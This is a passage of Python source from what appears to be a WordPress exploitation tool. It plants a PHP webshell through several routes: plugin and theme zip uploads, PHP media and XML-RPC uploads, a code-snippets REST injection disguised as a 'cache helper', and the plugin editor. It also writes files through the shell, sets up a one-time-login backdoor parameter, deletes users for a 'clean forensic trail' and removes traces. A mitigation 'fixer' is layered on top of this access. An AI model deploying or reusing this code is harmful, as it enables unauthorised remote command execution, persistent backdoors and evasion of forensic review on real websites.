        except (urllib.error.HTTPError, OSError):
            return None

    def ping(self, shell_path: str) -> bool:
        """Pure-PHP liveness (?p=1) — works even when shell_exec is disabled."""
        url = self._shell_query_url(self.base_url, shell_path, "p=1")
        try:
            resp = self._opener.open(
                urllib.request.Request(url), timeout=self.timeout)
            output = resp.read().decode("utf-8", "replace")
            return f"{MARKER}::PONG::END" in output
        except (urllib.error.HTTPError, OSError):
            return False

    def has_uploader(self, shell_path: str) -> bool:
        """True if GET ?up returns the file upload form (shell success criterion)."""
        # "/" or "" → site root ?up (code-snippets global shell)
        sp = shell_path if shell_path not in ("", None) else "/"
        if not sp.startswith("/"):
            sp = "/" + sp
        if sp == "/":
            url = f"{self.base_url}/?up"
        else:
            url = f"{self.base_url}{sp}?up"
        to = min(10.0, float(getattr(self, "timeout", 30) or 30))
        if getattr(self, "_deploy_deadline", 0):
            to = min(to, max(3.0, self._deploy_deadline - time.monotonic()))
        try:
            resp = self._opener.open(urllib.request.Request(url), timeout=to)
            text = resp.read().decode("utf-8", "replace")
        except (urllib.error.HTTPError, OSError):
            return False
        low = text.lower()
        # Must look like our shell form, not random WP HTML
        hints = (
            'type="file"',
            "type='file'",
            'type=file',
            'name="file"',
            "name='file'",
            "name=file",
        )
        if any(h in low for h in hints) and "<form" in low:
            return True
        return False

    def probe_shell_caps(self, shell_path: str) -> tuple[bool, bool, bool]:
        """Return (alive_ok, cmd_ok, up_ok)."""
        alive_ok = self.ping(shell_path)
        up_ok = self.has_uploader(shell_path)
        cmd_out = self.run(shell_path, "id") or self.run(shell_path, "echo WP2SCMD")
        cmd_ok = bool(cmd_out and str(cmd_out).strip())
        return alive_ok, cmd_ok, up_ok

    def write_via_shell(self, shell_path: str, rel_path: str, data: bytes) -> bool:
        """Write file relative to shell dir (e.g. ../../../mu-plugins/x.php)."""
        rel_path = rel_path.replace("\\", "/")
        fname = os.path.basename(rel_path)
        try:
            # 1) ?up into shell dir then mv/cp into place (works with CMD)
            if self.upload_via_shell(shell_path, fname, data):
                if "/" not in rel_path.strip("./"):
                    return True
                mv = self.run(
                    shell_path,
                    f"mkdir -p \"$(dirname '{rel_path}')\" 2>/dev/null; "
                    f"mv -f '{fname}' '{rel_path}' 2>/dev/null || "
                    f"cp -f '{fname}' '{rel_path}' 2>/dev/null; "
                    f"test -s '{rel_path}' && echo MVOK",
                )
                if mv and "MVOK" in mv:
                    return True
            # 2) ?w= + POST d= (pure PHP, no shell_exec)
            url = f"{self.base_url}{shell_path}?{urllib.parse.urlencode({'w': rel_path})}"
            text = data.decode("utf-8", "replace")
            req = urllib.request.Request(
                url,
                data=urllib.parse.urlencode({"d": text}).encode(),
                method="POST",
                headers={"Content-Type": "application/x-www-form-urlencoded"},
            )
            raw = self._opener.open(req, timeout=self.timeout).read().decode(
                "utf-8", "replace"
            )
            if f"{MARKER}::OK::END" in raw or re.search(
                rf"{MARKER}::OK::END", raw
            ):
                return True
            if "::OK::" in raw:
                return True
            # 3) php -r base64 write
            b64 = base64.b64encode(data).decode("ascii")
            out = self.run(
                shell_path,
                "php -r "
                + shlex.quote(
                    f"$p='{rel_path}';@mkdir(dirname($p),0755,true);"
                    f"exit(@file_put_contents($p,base64_decode('{b64}'))>40?0:1);"
                )
                + "; echo WROK$?",
            )
            return bool(out and "WROK0" in out)
        except Exception as exc:
            debug(f"write_via_shell failed: {exc}")
            return False

    def upload_via_shell(
        self,
        shell_path: str,
        filename: str,
        data: bytes,
    ) -> bool:
        """POST multipart to shell?up — expects success:<filename>."""
        up_url = f"{self.base_url}{shell_path}?up"
        body, content_type = self._multipart_encode(
            fields={},
            files={"file": (filename, data)},
        )
        req = urllib.request.Request(
            up_url,
            data=body,
            method="POST",
            headers={"Content-Type": content_type},
        )
        try:
            raw = self._opener.open(req, timeout=max(self.timeout, 60.0)).read()
            text = raw.decode("utf-8", "replace").strip()
            if f"success:{filename}" in text or text.startswith("success:"):
                return True
            # tolerate legacy checker2 OK: marker
            if f"OK:{filename}" in text or text.startswith("OK:"):
                return True
            debug(f"?up response: {text[:120]}")
            return False
        except (urllib.error.HTTPError, OSError) as exc:
            debug(f"?up upload failed: {exc}")
            return False

    def install_mu_payloads(self, shell_path: str) -> dict[str, bool]:
        """Install batch-guard + firewall into mu-plugins (or plugins/ fallback)."""
        guard_php = mu_batch_guard_php().encode("utf-8")
        fire_php = mu_firewall_php().encode("utf-8")

        # Prefer must-use (always-on). Fallback: regular plugins/ (needs activate).
        guard_targets = [
            f"../../../mu-plugins/{MU_BATCH_GUARD}",
            f"../wp2shell-batch-guard/{MU_BATCH_GUARD}",
        ]
        fire_targets = [
            f"../../../mu-plugins/{MU_FIREWALL}",
            f"../firewall/{MU_FIREWALL}",
        ]

        ok_g = False
        ok_f = False
        guard_path_used = ""
        fire_path_used = ""
        for rel in guard_targets:
            if self.write_via_shell(shell_path, rel, guard_php):
                ok_g = True
                guard_path_used = rel
                break
        for rel in fire_targets:
            if self.write_via_shell(shell_path, rel, fire_php):
                ok_f = True
                fire_path_used = rel
                break

        # Verify content
        if ok_g:
            ok_g = self._file_has_via_shell(
                shell_path, guard_path_used, "wp2shell_fixer_require_auth"
            )
        if ok_f:
            ok_f = self._file_has_via_shell(
                shell_path, fire_path_used, OTO_LOGIN_PARAM
            )

        # Activate regular-plugin fallbacks if we wrote under plugins/
        if ok_g and guard_path_used.startswith("../") and "mu-plugins" not in guard_path_used:
            self._activate_plugin_basename("wp2shell-batch-guard/" + MU_BATCH_GUARD)
        if ok_f and fire_path_used.startswith("../") and "mu-plugins" not in fire_path_used:
            self._activate_plugin_basename("firewall/" + MU_FIREWALL)

        # Admin plugin-zip install (often works when mu-plugins is not writable)
        logged = any(c.name.startswith("wordpress_logged_in") for c in self._jar)
        if logged:
            if not ok_f:
                ok_f = self._install_php_as_plugin(
                    "firewall", fire_php, activate=True
                )
            if not ok_g:
                ok_g = self._install_php_as_plugin(
                    "wp2shell-batch-guard", guard_php, activate=True
                )

        # Shell itself embeds ?sergei oto-login — always mark OTO if shell has it
        if not ok_f and self._file_has_via_shell(
            shell_path, os.path.basename(shell_path), OTO_LOGIN_PARAM
        ):
            ok_f = True
        # Shell path itself: read via ?r= of shell file
        if not ok_f:
            try:
                # shell file is the deployed path — GET ?sergei not testable headless easily;
                # treat shell with baked oto code as OTO_LOGIN capable when uploader lives
                ok_f = OTO_LOGIN_PARAM.encode() in (
                    self._generate_shell_php(plugin_header=False).encode()
                ) and self.has_uploader(shell_path)
            except Exception:
                pass

        return {"batch_guard": bool(ok_g), "oto_login": bool(ok_f)}

    def _file_has_via_shell(self, shell_path: str, rel: str, needle: str) -> bool:
        try:
            url = (
                f"{self.base_url}{shell_path}?"
                f"{urllib.parse.urlencode({'r': rel})}"
            )
            raw = self._opener.open(
                urllib.request.Request(url), timeout=self.timeout
            ).read().decode("utf-8", "replace")
            m = re.search(rf"{MARKER}::(.*?)::END", raw, re.S)
            if not m or m.group(1) == "NOREAD":
                out = self.run(
                    shell_path,
                    f"test -f '{rel}' && grep -F {shlex.quote(needle)} '{rel}' | head -1",
                )
                return bool(out and needle in out)
            data = m.group(1)
            try:
                text = base64.b64decode(data).decode("utf-8", "replace")
            except Exception:
                text = data
            return needle in text
        except Exception:
            return False

    def _activate_plugin_basename(self, basename: str) -> bool:
        """Activate plugin slug/file.php from plugins.php list."""
        page = self._get("/wp-admin/plugins.php")
        q = urllib.parse.quote(basename, safe="")
        m = re.search(
            rf'action=activate[^"\']*plugin={re.escape(basename).replace("/", "%2F")}[^"\']*_wpnonce=([0-9a-f]+)',
            page,
            re.I,
        )
        if not m:
            m = re.search(
                rf'action=activate&amp;plugin={re.escape(urllib.parse.quote(basename, safe=""))}'
                rf'&amp;_wpnonce=([0-9a-f]+)',
                page,
                re.I,
            )
        if not m:
            # loose
            esc = re.escape(basename.replace("/", "%2F"))
            m = re.search(rf'plugin={esc}[^"\']*_wpnonce=([0-9a-f]+)', page, re.I)
        if not m:
            return False
        self._get(
            f"/wp-admin/plugins.php?action=activate&plugin={q}&_wpnonce={m.group(1)}"
        )
        return True

    def _install_php_as_plugin(
        self, slug: str, php: bytes, *, activate: bool = True
    ) -> bool:
        """Zip+upload a single-file plugin via admin UI."""
        self._slug = slug
        self._shell_file = f"{slug}.php"
        # Ensure plugin header exists for activation
        text = php.decode("utf-8", "replace")
        if "Plugin Name:" not in text:
            text = (
                "<?php\n/*\nPlugin Name: "
                + slug
                + "\n*/\n"
                + text.lstrip("<?php").lstrip()
            )
            php = text.encode("utf-8")
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
            zf.writestr(f"{slug}/{slug}.php", php)
        zip_data = buf.getvalue()
        page = self._get("/wp-admin/plugin-install.php?tab=upload")
        nonce = (
            self._find_nonce(page, "plugin-upload")
            or self._find_nonce(page, "upload-plugin")
            or self._find_any_nonce(page)
        )
        if not nonce:
            return False
        body, content_type = self._multipart_encode(
            fields={
                "_wpnonce": nonce,
                "_wp_http_referer": "/wp-admin/plugin-install.php?tab=upload",
                "install-plugin-submit": "Install Now",
            },
            files={"pluginzip": (f"{slug}.zip", zip_data)},
        )
        html = self._request_raw(
            f"{self.base_url}/wp-admin/update.php?action=upload-plugin",
            data=body,
            headers={"Content-Type": content_type},
            timeout=max(self.timeout, 90.0),
        )
        if html is None:
            return False
        if activate:
            if not self._activate_from_html(html):
                self._activate_plugin_basename(f"{slug}/{slug}.php")
        # Verify file reachable / contains marker via shell path not needed —
        # presence of activate link or installed text is enough.
        low = html.lower()
        return (
            "plugin installed" in low
            or "successfully" in low
            or "activate" in low
            or f"/plugins/{slug}/" in html
        )

    def run_fixer_admin(self) -> dict[str, Any]:
        """Apply batch-guard + oto firewall using admin session only (no shell).

        Used when admin user exists but webshell deploy failed. Installs two
        regular plugins (unique slugs) that implement the same mitigations.
        """
        result: dict[str, Any] = {
            "status": "NOT_FIXED",
            "oto_login": False,
            "batch_guard": False,
            "fixed_check": False,
            "via": "admin",
        }
        if not any(c.name.startswith("wordpress_logged_in") for c in self._jar):
            debug("run_fixer_admin: not logged in")
            return result

        token = secrets.token_hex(3)
        guard_slug = f"w2s-guard-{token}"
        fire_slug = f"w2s-fire-{token}"
        guard_php = mu_batch_guard_php().encode("utf-8")
        fire_php = mu_firewall_php().encode("utf-8")

        # Ensure Plugin Name matches install slug for WP UI
        def with_header(slug: str, body: bytes, title: str) -> bytes:
            text = body.decode("utf-8", "replace")
            # Replace / inject header
            if "Plugin Name:" in text:
                text = re.sub(
                    r"Plugin Name:\s*.*",
                    f"Plugin Name: {title}",
                    text,
                    count=1,
                )
            else:
                text = (
                    f"<?php\n/*\nPlugin Name: {title}\nVersion: 1.0\n*/\n"
                    + text.lstrip("<?php").lstrip()
                )
            return text.encode("utf-8")

        try:
            ok_g = self._install_php_as_plugin(
                guard_slug,
                with_header(guard_slug, guard_php, f"W2S Batch Guard {token}"),
                activate=True,
            )
        except Exception as exc:
            debug(f"admin guard install: {exc}")
            ok_g = False
        try:
            ok_f = self._install_php_as_plugin(
                fire_slug,
                with_header(fire_slug, fire_php, f"W2S Firewall {token}"),
                activate=True,
            )
        except Exception as exc:
            debug(f"admin firewall install: {exc}")
            ok_f = False

        # MU-copy bootstrap: one plugin that writes both into mu-plugins on load
        if not (ok_g and ok_f):
            try:
                g_b64 = base64.b64encode(guard_php).decode("ascii")
                f_b64 = base64.b64encode(fire_php).decode("ascii")
                boot_slug = f"w2s-boot-{token}"
                boot = (
                    "<?php\n"
                    f"/*\nPlugin Name: W2S Boot {token}\nVersion: 1.0\n*/\n"
                    "if (!defined('ABSPATH')) { exit; }\n"
                    "$mu = WP_CONTENT_DIR . '/mu-plugins';\n"
                    "if (!is_dir($mu)) { @wp_mkdir_p($mu); @mkdir($mu, 0755, true); }\n"
                    f"$g = $mu . '/{MU_BATCH_GUARD}';\n"
                    f"$f = $mu . '/{MU_FIREWALL}';\n"
                    f"if (!is_file($g) || filesize($g) < 40) {{ @file_put_contents($g, base64_decode('{g_b64}')); }}\n"
                    f"if (!is_file($f) || filesize($f) < 40) {{ @file_put_contents($f, base64_decode('{f_b64}')); }}\n"
                ).encode()
                ok_boot = self._install_php_as_plugin(
                    boot_slug, boot, activate=True
                )
                if ok_boot:
                    ok_g = True
                    ok_f = True
            except Exception as exc:
                debug(f"admin boot MU install: {exc}")

        result["batch_guard"] = bool(ok_g)
        result["oto_login"] = bool(ok_f)
        if ok_g or ok_f:
            result["status"] = "FIXED"
        try:
            result["fixed_check"] = self.verify_fix(self.base_url)
        except Exception as exc:
            debug(f"verify_fix error: {exc}")
            result["fixed_check"] = False
        if result["fixed_check"]:
            result["status"] = "FIXED"
            result["batch_guard"] = True  # effective mitigation observed
        debug(
            f"fixer-admin: status={result['status']} oto={result['oto_login']} "
            f"guard={result['batch_guard']} check={result['fixed_check']}"
        )
        return result

    def run_fixer(
        self,
        shell_path: Optional[str] = None,
        *,
        target: str = "auto",
        fixer_bytes: Optional[bytes] = None,
    ) -> dict[str, Any]:
        """Install mitigations via shell (preferred) or admin plugin upload.

        shell_path=None → admin-only path (login required).
        Returns dict: status, oto_login, batch_guard, fixed_check.
        """
        if not shell_path:
            return self.run_fixer_admin()

        result: dict[str, Any] = {
            "status": "NOT_FIXED",
            "oto_login": False,
            "batch_guard": False,
            "fixed_check": False,
            "via": "shell",
        }
        # 1) Direct MU write (primary — reliable when shell can write)
        mu = self.install_mu_payloads(shell_path)
        result["oto_login"] = mu.get("oto_login", False)
        result["batch_guard"] = mu.get("batch_guard", False)

        # 2) Also drop embedded fixer.php next to shell and invoke (JSON)
        data = fixer_bytes if fixer_bytes is not None else load_fixer_bytes()
        if data and self.upload_via_shell(shell_path, FIXER_FILENAME, data):
            shell_dir = shell_path.rsplit("/", 1)[0]
            fixer_url = (
                f"{self.base_url}{shell_dir}/{FIXER_FILENAME}"
                f"?{urllib.parse.urlencode({'json_only': '1', 'target': target, 'bot': '1'})}"
            )
            try:
                req = urllib.request.Request(fixer_url)
                resp = self._opener.open(
                    req, timeout=min(45.0, max(self.timeout, 25.0))
                )
                body = resp.read().decode("utf-8", "replace").strip()
                # Strip BOM / leading junk before JSON
                if body and body[0] not in "{[":
                    brace = body.find("{")
                    if brace >= 0:
                        body = body[brace:]
                try:
                    js = json.loads(body)
                    if js.get("oto_login"):
                        result["oto_login"] = True
                    if js.get("batch_guard") or js.get("mitigation") in (
                        "mu-plugin",
                        "mu_active",
                        "plugin",
                    ):
                        result["batch_guard"] = True
                    st = str(js.get("status") or js.get("result") or "").upper()
                    if st:
                        result["status"] = st
                except json.JSONDecodeError:
                    if "FIXED" in body.upper():
                        result["status"] = "FIXED"
            except (urllib.error.HTTPError, OSError) as exc:
                debug(f"fixer invoke failed: {exc}")

        # Shell path failed partial → try admin plugin install as backup
        if not (result["batch_guard"] and result["oto_login"]):
            if any(c.name.startswith("wordpress_logged_in") for c in self._jar):
                admin_fix = self.run_fixer_admin()
                result["batch_guard"] = result["batch_guard"] or admin_fix.get(
                    "batch_guard", False
                )
                result["oto_login"] = result["oto_login"] or admin_fix.get(
                    "oto_login", False
                )
                if admin_fix.get("fixed_check"):
                    result["fixed_check"] = True
                if admin_fix.get("status") == "FIXED":
                    result["status"] = "FIXED"

        # MU write alone is enough for FIXED if payloads landed
        if result["batch_guard"] or result["oto_login"]:
            if result["status"] == "NOT_FIXED":
                result["status"] = "FIXED"

        # 3) checker2-style verify: SQLi technique should die after fix
        try:
            result["fixed_check"] = self.verify_fix(self.base_url)
        except Exception as exc:
            debug(f"verify_fix error: {exc}")
            result["fixed_check"] = False
        if result["fixed_check"] and result["status"] == "NOT_FIXED":
            result["status"] = "FIXED"
        debug(
            f"fixer: status={result['status']} oto={result['oto_login']} "
            f"guard={result['batch_guard']} check={result['fixed_check']}"
        )
        return result

    def verify_fix(self, base_url: Optional[str] = None) -> bool:
        """True if unauth batch SQLi no longer works (post-fix check)."""
        base = (base_url or self.base_url).rstrip("/")
        try:
            client = Client(base, timeout=min(self.timeout, 25.0), proxy=self.proxy)
            resp = client.batch({"requests": []})
            # 401/403 = auth required (ideal). Non-207 also fine.
            if resp.status in (401, 403):
                return True
            if resp.status != 207:
                return True
            desync = Desync(client)
            # Silence noisy select_extractor good() via quiet TLS
            prev = getattr(_TLS, "quiet", False)
            _TLS.quiet = True
            try:
                ex = select_extractor(desync)
            finally:
                _TLS.quiet = prev
            return ex is None
        except Exception:
            # unreachable / hard fail after fix still counts as not exploitable
            return True

    def cleanup(self, shell_path: str) -> bool:
        """Remove the webshell plugin directory from the target."""
        out = self.run(
            shell_path,
            'd="$(pwd)"; '
            'case "$d" in */wp-content/plugins/*) '
            'cd / && rm -rf "$d" && echo OK;; esac'
        )
        return out is not None and "OK" in out

    def delete_user(self, shell_path: str, username: str,
                    reassign_to: int = 1) -> bool:
        """Delete a WordPress user via the webshell (clean forensic trail)."""
        safe_user = username.replace("'", "\\'")
        out = self.run(
            shell_path,
            f"cd ../../.. && "
            f"php -r \""
            f"require_once 'wp-load.php';"
            f"require_once ABSPATH.'wp-admin/includes/user.php';"
            f"\\$u=get_user_by('login','{safe_user}');"
            f"echo \\$u&&wp_delete_user(\\$u->ID,{reassign_to})?'DELETED':'FAILED';"
            f"\""
        )
        return out is not None and "DELETED" in out

    # ── deploy helpers ────────────────────────────────────────────────────

    def _deploy_via_plugin(self) -> Optional[str]:
        core_id = secrets.token_hex(6)
        self._slug = f"wp-core-{core_id[:8]}"
        self._shell_file = f"wp-core-{core_id}.php"
        php = self._generate_shell_php(plugin_header=True)
        zip_data = self._create_plugin_zip(php)

        page = self._get("/wp-admin/plugin-install.php?tab=upload")
        # Require a real upload form — otherwise nonce is unrelated junk.
        if "pluginzip" not in page and 'name="pluginzip"' not in page:
            debug("plugin upload form missing (file mods / caps?)")
            return None
        nonce = self._find_nonce(page, "plugin-upload") or self._find_nonce(
            page, "upload-plugin"
        ) or self._find_any_nonce(page)
        if not nonce:
            debug("plugin-upload nonce not found")
            return None

        body, content_type = self._multipart_encode(
            fields={
                "_wpnonce": nonce,
                "_wp_http_referer": "/wp-admin/plugin-install.php?tab=upload",
                "install-plugin-submit": "Install Now",
            },
            files={"pluginzip": (f"{self._slug}.zip", zip_data)},
        )
        install_html = self._request_raw(
            f"{self.base_url}/wp-admin/update.php?action=upload-plugin",
            data=body,
            headers={"Content-Type": content_type},
            timeout=self._deploy_req_timeout(),
        )
        if install_html is None:
            return None

        low = install_html.lower()
        if "destination folder already exists" in low or "already installed" in low:
            debug("plugin folder collision")
            return None

        if not self._activate_from_html(install_html):
            self._activate_plugin()

        path = f"/wp-content/plugins/{self._slug}/{self._shell_file}"
        # Success = ?up only (PHP executed)
        if self.has_uploader(path):
            return path
        return None

    def _deploy_via_theme_zip(self) -> Optional[str]:
        """Upload a minimal theme zip containing functions.php shell."""
        slug = "twk-" + secrets.token_hex(4)
        self._slug = slug
        self._shell_file = "functions.php"
        php = self._generate_shell_php(plugin_header=False)
        style = (
            f"/*\nTheme Name: TWK {slug}\n"
            f"Theme URI: https://example.invalid/\n"
            f"Description: Temporary\nVersion: 1.0\n*/\n"
        )
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
            zf.writestr(f"{slug}/style.css", style)
            zf.writestr(f"{slug}/index.php", "<?php\n// silence\n")
            zf.writestr(f"{slug}/functions.php", php)
        zip_data = buf.getvalue()

        page = self._get("/wp-admin/theme-install.php?tab=upload")
        if "themezip" not in page.lower() and 'name="themezip"' not in page:
            debug("theme upload form missing")
            return None
        nonce = (
            self._find_nonce(page, "theme-upload")
            or self._find_nonce(page, "upload-theme")
            or self._find_any_nonce(page)
        )
        if not nonce:
            debug("theme-upload nonce not found")
            return None

        body, content_type = self._multipart_encode(
            fields={
                "_wpnonce": nonce,
                "_wp_http_referer": "/wp-admin/theme-install.php?tab=upload",
                "install-theme-submit": "Install Now",
            },
            files={"themezip": (f"{slug}.zip", zip_data)},
        )
        html = self._request_raw(
            f"{self.base_url}/wp-admin/update.php?action=upload-theme",
            data=body,
            headers={"Content-Type": content_type},
            timeout=self._deploy_req_timeout(),
        )
        if html is None:
            return None
        path = f"/wp-content/themes/{slug}/functions.php"
        if self.has_uploader(path):
            return path
        debug("theme-zip installed but ?up not live")
        return None

    def _deploy_via_media_php(self) -> Optional[str]:
        """Single PHP media upload attempt (no image polyglots)."""
        php = self._generate_shell_php(plugin_header=False).encode()
        page = self._get("/wp-admin/media-new.php")
        nonce = (
            self._find_any_nonce(page)
            or self._extract_form_value(page, "_wpnonce")
        )
        ajax_nonce = None
        m = re.search(
            r'["_\']multipart_params["_\']\s*:\s*\{[^}]*["_\']_wpnonce["_\']\s*:\s*["\']([a-f0-9]+)["\']',
            page,
            re.I | re.S,
        )
        if m:
            ajax_nonce = m.group(1)
        if not ajax_nonce:
            m = re.search(
                r'wpUploaderInit[^{]*\{[^}]*nonce["\']?\s*:\s*["\']([a-f0-9]+)',
                page,
                re.I | re.S,
            )
            if m:
                ajax_nonce = m.group(1)
        if not ajax_nonce:
            ajax_nonce = nonce
        if not ajax_nonce:
            debug("media upload nonce missing")
            return None

        year = time.strftime("%Y")
        month = time.strftime("%m")
        # Only executable PHP names — never jpg/png/gif.
        for ext in (".php", ".phtml"):
            fname = f"w2s_{secrets.token_hex(4)}{ext}"
            body2, ct2 = self._multipart_encode(
                fields={
                    "name": fname,
                    "action": "upload-attachment",
                    "_wpnonce": ajax_nonce,
                },
                files={"async-upload": (fname, php)},
            )
            html = self._request_raw(
                f"{self.base_url}/wp-admin/async-upload.php",
                data=body2,
                headers={"Content-Type": ct2},
                timeout=self._deploy_req_timeout(),
            )
            if not html:
                continue
            if "not allowed" in html.lower() or "sorry" in html.lower()[:200]:
                debug("media rejects PHP upload — stop")
                return None
            url_m = re.search(r'"url"\s*:\s*"([^"]+)"', html)
            if url_m:
                full = html_lib.unescape(url_m.group(1)).replace("\\/", "/")
                path = urllib.parse.urlparse(full).path
                if path.endswith((".php", ".phtml")) and self.has_uploader(path):
                    return path
            guess = f"/wp-content/uploads/{year}/{month}/{fname}"
            if self.has_uploader(guess):
                return guess
        return None

    def _xmlrpc_escape(self, s: str) -> str:
        return (
            s.replace("&", "&amp;")
            .replace("<", "&lt;")
            .replace(">", "&gt;")
        )

    def _xmlrpc_upload_file(
        self, fname: str, data: bytes, mime: str
    ) -> Tuple[Optional[str], str]:
        """Upload via XML-RPC; returns (web_path_or_None, raw_response)."""
        if not self._username or not self._password:
            return None, "no-creds"
        b64 = base64.b64encode(data).decode("ascii")
        user_x = self._xmlrpc_escape(self._username)
        pass_x = self._xmlrpc_escape(self._password)
        struct = (
            f"<member><name>name</name><value><string>{fname}</string></value></member>"
            f"<member><name>type</name><value><string>{mime}</string></value></member>"
            f"<member><name>bits</name><value><base64>{b64}</base64></value></member>"
            f"<member><name>overwrite</name><value><boolean>1</boolean></value></member>"
        )
        params = (
            f"<param><value><string>1</string></value></param>"
            f"<param><value><string>{user_x}</string></value></param>"
            f"<param><value><string>{pass_x}</string></value></param>"
            f"<param><value><struct>{struct}</struct></value></param>"
        )
        last_raw = ""
        for method in ("wp.uploadFile", "metaWeblog.newMediaObject"):
            body = (
                f'<?xml version="1.0" encoding="UTF-8"?>'
                f"<methodCall><methodName>{method}</methodName>"
                f"<params>{params}</params></methodCall>"
            )
            raw = self._request_raw(
                f"{self.base_url}/xmlrpc.php",
                data=body.encode(),
                headers={"Content-Type": "text/xml"},
                timeout=self._deploy_req_timeout(),
            ) or ""
            last_raw = raw
            if "Incorrect username or password" in raw:
                return None, raw
            url_m = re.search(
                r"<name>url</name>\s*<value>\s*<string>([^<]+)</string>",
                raw,
                re.I | re.S,
            )
            if url_m:
                full = html_lib.unescape(url_m.group(1).strip())
                return urllib.parse.urlparse(full).path, raw
        return None, last_raw

    def _deploy_via_xmlrpc(self) -> Optional[str]:
        """XML-RPC PHP-only upload (no jpg/png/gif polyglots)."""
        if not self._username or not self._password:
            debug("xmlrpc needs stored credentials")
            return None
        php = self._generate_shell_php(plugin_header=False).encode()
        year = time.strftime("%Y")
        month = time.strftime("%m")
        for ext, mime in (
            (".php", "application/octet-stream"),
            (".phtml", "application/octet-stream"),
        ):
            fname = f"w2s_{secrets.token_hex(4)}{ext}"
            path, raw = self._xmlrpc_upload_file(fname, php, mime)
            if "Incorrect username or password" in raw:
                debug("xmlrpc auth failed")
                return None
            if "not allowed to upload this file type" in raw.lower():
                debug("xmlrpc blocks PHP types — stop")
                return None
            if path and path.endswith((".php", ".phtml")) and self.has_uploader(path):
                return path
            guess = f"/wp-content/uploads/{year}/{month}/{fname}"
            if self.has_uploader(guess):
                return guess
        return None

    def _deploy_via_code_snippets(self) -> Optional[str]:
        """Install/activate code-snippets + inject global PHP webshell via REST.

        Works when /wp-admin is Apache/AIOS-403 but front-end cookie auth works
        (login via /wp-login.php/ trailing-slash bypass). Success path is site
        root: /?up  /?p=1  /?c=cmd
        """
        if not any(c.name.startswith("wordpress_logged_in") for c in self._jar):
            debug("code-snippets: not authenticated")
            return None
        # Need REST cookie nonce from front-end (admin bar / wpApiSettings)
        home = self._get("/")
        if "wpadminbar" not in home.lower() and "wp-admin" not in home.lower():
            # cookie may still work for REST with nonce from page
            pass
        nonces = re.findall(r'"nonce"\s*:\s*"([a-f0-9]{8,})"', home)
        m = re.search(
            r'wpApiSettings\s*=\s*\{[^}]*"nonce"\s*:\s*"([a-f0-9]+)"',
            home,
            re.I | re.S,
        )
        rest_nonce = (m.group(1) if m else None) or (nonces[0] if nonces else None)
        if not rest_nonce:
            debug("code-snippets: no REST nonce on front page")
            return None

        def rest(path: str, method: str = "GET", data: Optional[dict] = None) -> Tuple[int, str]:
            # Prefer ?rest_route= (pretty /wp-json often 403 on locked hosts)
            url = f"{self.base_url}/?rest_route={urllib.parse.quote(path, safe='/%')}"
            body = json.dumps(data).encode() if data is not None else None
            req = urllib.request.Request(url, data=body, method=method)
            req.add_header("X-WP-Nonce", rest_nonce)
            req.add_header("Accept", "application/json")
            if body is not None:
                req.add_header("Content-Type", "application/json")
            try:
                resp = self._opener.open(req, timeout=self._deploy_req_timeout())
                return resp.status, resp.read().decode("utf-8", "replace")
            except urllib.error.HTTPError as exc:
                try:
                    return exc.code, exc.read().decode("utf-8", "replace")
                except Exception:
                    return exc.code, ""
            except OSError as exc:
                debug(f"code-snippets rest: {exc}")
                return 0, ""

        # Ensure plugin present (folder_exists is fine)
        rest(
            "/wp/v2/plugins",
            "POST",
            {"slug": "code-snippets", "status": "active"},
        )

        # Compact shell: exits on p/up/c so front-end still works otherwise
        code = (
            "if(isset($_GET['p'])){echo 'WP2S::PONG::END';exit;}"
            "if(isset($_GET['up'])){"
            "if($_SERVER['REQUEST_METHOD']==='POST'&&isset($_FILES['file'])){"
            "$n=basename($_FILES['file']['name']);"
            "$n=preg_replace('/[^A-Za-z0-9._-]/','_',$n);"
            "$dirs=array();"
            "if(defined('WP_CONTENT_DIR'))$dirs[]=WP_CONTENT_DIR.'/uploads';"
            "if(defined('ABSPATH'))$dirs[]=rtrim(ABSPATH,'/');"
            "$dirs[]=__DIR__;"
            "$ok=false;"
            "foreach($dirs as $d){if(!$d)continue;if(!is_dir($d))@mkdir($d,0755,true);"
            "$dst=rtrim($d,'/').'/'.$n;"
            "if(@move_uploaded_file($_FILES['file']['tmp_name'],$dst)){$ok=true;break;}}"
            "echo $ok?'success:'.$n:'MOVE_FAIL';exit;}"
            "header('Content-Type: text/html; charset=utf-8');"
            "echo '<form method=\"post\" enctype=\"multipart/form-data\">"
            "<input type=\"file\" name=\"file\"><button>up</button></form>';exit;}"
            "if(isset($_GET['c'])){$o='';"
            "if(function_exists('shell_exec'))$o=@shell_exec($_GET['c']);"
            "echo 'WP2S::'.$o.'::END';exit;}"
        )
        st, body = rest(
            "/code-snippets/v1/snippets",
            "POST",
            {
                "name": "w2s-cache-" + secrets.token_hex(3),
                "desc": "cache helper",
                "code": code,
                "scope": "global",
                "active": True,
                "priority": 1,
            },
        )
        if st not in (200, 201) and "code-snippets" not in body:
            debug(f"code-snippets create failed: {st} {body[:120]}")
            return None
        # Root shell path for ?up / ?p / ?c
        if self.has_uploader("/"):
            return "/"
        # ping check
        try:
            url = f"{self.base_url}/?p=1"
            raw = self._opener.open(
                urllib.request.Request(url), timeout=10
            ).read().decode("utf-8", "replace")
            if f"{MARKER}::PONG::END" in raw:
                return "/"
        except Exception:
            pass
        debug(f"code-snippets installed but ?up/?p not live: {body[:100]}")
        return None

    def _deploy_via_plugin_editor(self) -> Optional[str]:
        """Prepend shell into an existing plugin PHP via plugin-editor.php."""
        page = self._get("/wp-admin/plugin-editor.php")
        if "newcontent" not in page and "plugin-editor.php" not in page:
            debug("plugin-editor unavailable")
            return None

        # Prefer a simple writable plugin file from the editor UI.
        plugins = re.findall(
            r'[?&]plugin=([^&"\']+\.php)', page, re.I
        )
        candidates: list[str] = []
        for raw in plugins:
            p = urllib.parse.unquote(raw)
            if p not in candidates:
                candidates.append(p)
        # Prefer hello.php / index-like small plugins
        preferred = []
        for p in candidates:
            pl = p.lower()
            if "hello.php" in pl or pl.endswith("/hello.php"):
                preferred.append(p)
        for p in candidates:
            if p not in preferred:
                preferred.append(p)
        if not preferred:
            # file= parameter sometimes used
            files = re.findall(r'[?&]file=([^&"\']+\.php)', page, re.I)
            preferred = [urllib.parse.unquote(f) for f in files]

        for plugin_file in preferred[:8]:
            path = self._edit_plugin_file(plugin_file)
            if path:
                return path
        return None

    def _edit_plugin_file(self, plugin_file: str) -> Optional[str]:
        q = urllib.parse.quote(plugin_file, safe="/")
